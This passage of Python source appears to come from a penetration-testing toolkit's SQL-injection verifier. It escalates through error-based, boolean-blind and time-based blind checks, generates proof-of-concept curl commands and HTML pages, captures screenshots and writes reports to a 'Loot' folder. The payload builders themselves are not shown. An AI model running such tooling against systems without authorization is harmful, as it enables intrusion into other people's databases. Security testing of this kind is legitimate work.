        if err_sum["confirmed"]:
            hit = err_sum["confirmed"]
            row.update(confirmed=True, verdict="confirmed_error", technique="error",
                       db_engine_guess=hit["engine"],
                       evidence_name=f"error_breakout_{hit['char']}",
                       evidence_payload=hit["payload"])
        else:
            for p in err_sum["probes"]:
                if "error" not in p and p.get("signature"):
                    print(f"    -> probe {p['char']!r}: signature {p['signature']['engine']} "
                          f"({p['signature']['match']!r})")

        # ---- tier 2: boolean-based blind
        if not row["confirmed"]:
            bool_sum = run_boolean_tier(session, cand, hosts, base, baseline,
                                       args.timeout, args.delay)
            row["boolean_tier"] = bool_sum
            if bool_sum["confirmed"]:
                rec = bool_sum["confirmed"]
                row.update(confirmed=True, verdict="confirmed_boolean", technique="boolean",
                           evidence_name=f"boolean_{rec['name']}_false_divergence",
                           evidence_payload=rec["false_payload"],
                           boolean_true_payload=rec["true_payload"])

        # ---- tier 3: time-based blind (last resort)
        if not row["confirmed"] and not args.no_time:
            time_sum = run_time_tier(session, cand, hosts, base, baseline,
                                     args.timeout, args.delay, args.time_delay,
                                     args.time_repeats)
            row["time_tier"] = time_sum
            if time_sum["confirmed"]:
                rec = time_sum["confirmed"]
                row.update(confirmed=True, verdict="confirmed_time", technique="time",
                           db_engine_guess=rec["dialect"].removesuffix("_numeric"),
                           evidence_name=f"time_{rec['dialect']}",
                           evidence_payload=rec["sleep_payload"],
                           timing_delta_s=rec["timing_delta_s"])

        # ---- verdict fallbacks for anything not confirmed
        if not row["confirmed"]:
            review = err_sum.get("review") or (row.get("boolean_tier") or {}).get("review")
            if review:
                row.update(verdict="needs_manual_review", review_reason=review["reason"])
            elif any(p.get("status_anomaly") for p in err_sum["probes"]):
                row.update(verdict="anomalous_no_signature",
                           review_reason="server error (5xx) on a breakout probe with no "
                                         "recognizable DB error signature -- WAF, app crash, "
                                         "or a suppressed DB error worth a manual look")
            else:
                row["verdict"] = "no_signal"

        if row["confirmed"]:
            row["poc_curl"] = build_poc_curl(cand, row["evidence_payload"])
            print(f"    -> CONFIRMED ({row['technique']}"
                  + (f", engine guess: {row['db_engine_guess']}" if row["db_engine_guess"] else "")
                  + ")")
            print(f"       PoC: {row['poc_curl']}")

            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "sqli", finding_index, host, cand.param)

            if cand.method == "GET":
                row["poc_url"] = common.set_param(cand.url, cand.param, row["evidence_payload"])
            if browser_ok and cand.method == "GET":
                time.sleep(args.delay)
                poc_url = row["poc_url"]
                png_path = finding_dir / "screenshot.png"
                sres = common.browser_screenshot(poc_url, png_path, args.timeout)
                if sres.get("saved"):
                    row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                    print("       screenshot saved")
                elif sres.get("error"):
                    print(f"       screenshot capture error: {sres['error']}")
            elif cand.method == "POST":
                print("       (POST finding -- no screenshot in this version)")

            poc_html_text = build_poc_html(cand, row)
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(poc_html_text, encoding="utf-8")
            row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {row['poc_html']}")
        else:
            print(f"    -> verdict: {row['verdict']}"
                  + (f" ({row['review_reason']})" if row["review_reason"] else ""))

        report_rows.append(row)

    out_dir = root / "Loot" / "verification" / "sqli"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "sqli_verification.json"
    out_txt = out_dir / "sqli_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/sqli.py -- active SQL-injection verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Tiers (escalation order): 1 error-based (breakout probe + DB error signature,",
        "confirmed only when the signature reproduces on an identical resend AND a",
        "non-quote control probe stays clean), 2 boolean-based blind (true/false/baseline",
        "three-way comparison, confirmed only when the divergent false leg reproduces),",
        "3 time-based blind (sleep vs zero-delay control, confirmed only across multiple",
        "repeats, each >= 90% of the requested delay AND >= 2x the control/baseline timing).",
        "The '' double-single-quote repair is recorded as supporting information only,",
        "never a gate -- on genuinely vulnerable string-context endpoints it often errors",
        "too (adjacent string literals), so gating on it would reject real findings.",
        "",
        "Verdicts: confirmed_error | confirmed_boolean | confirmed_time | no_signal |",
        "needs_manual_review (real-looking signal that doesn't meet confirmation",
        "discipline) | anomalous_no_signature (5xx with no recognizable DB error text) |",
        "request_error. All payloads are read-only -- no UNION extraction, no writes.",
        "A PoC curl reproduces the finding standalone; for boolean findings the PoC uses",
        "the FALSE payload (run it next to the plain URL to see the page flip).",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  base value: {_safe_text(row['base_value'])}")
        lines.append(f"  verdict: {row['verdict']}"
                     + (f" [technique: {row['technique']}]" if row["technique"] else ""))
        if row.get("db_engine_guess"):
            lines.append(f"  db engine guess: {row['db_engine_guess']}")
        if row.get("review_reason"):
            lines.append(f"  review reason: {row['review_reason']}")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (evidence: {row['evidence_name']}): "
                         f"{_safe_text(row['evidence_payload'])}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("timing_delta_s") is not None:
                lines.append(f"  timing delta: {row['timing_delta_s']}s over the zero-delay control")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")

        et = row.get("error_tier") or {}
        for p in et.get("probes", []):
            if "error" in p:
                lines.append(f"    probe {p['char']!r}: request error: {_safe_text(p['error'])}")
                continue
            sig = p.get("signature")
            extra = ""
            if p.get("hit"):
                h = p["hit"]
                extra = (f" reproduced={h['reproduced']} control_sig={bool(h['control_signature'])} "
                         f"repair_sig={bool(h['repair_signature'])}")
            lines.append(f"    probe {p['char']!r}: status={p['status']} len={p['length']}"
                         f" sig={'yes(' + sig['engine'] + ')' if sig else 'no'}{extra}")
        bt = row.get("boolean_tier") or {}
        for p in bt.get("pairs", []):
            if "error" in p:
                lines.append(f"    bool pair {p['name']}: request error: {_safe_text(p['error'])}")
                continue
            lines.append(f"    bool pair {p['name']} ({p['shape']}): "
                         f"true~baseline={p['true_like_baseline']} "
                         f"false~baseline={p['false_like_baseline']} "
                         f"true~false={p['true_like_false']}"
                         + (" [inverse OR signal]" if p.get("inverse_signal") else ""))
        tt = row.get("time_tier") or {}
        for a in tt.get("attempts", []):
            if "error" in a:
                lines.append(f"    time {a['dialect']}: request error: {_safe_text(a['error'])}")
                continue
            verdict = ("CONFIRMED" if tt.get("confirmed") is a else
                       ("passed" if a.get("passed") else "no delay detected"))
            lines.append(f"    time {a['dialect']}: control={a['control_elapsed_s']}s "
                         f"samples={a['sleep_samples_s']} -> {verdict}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
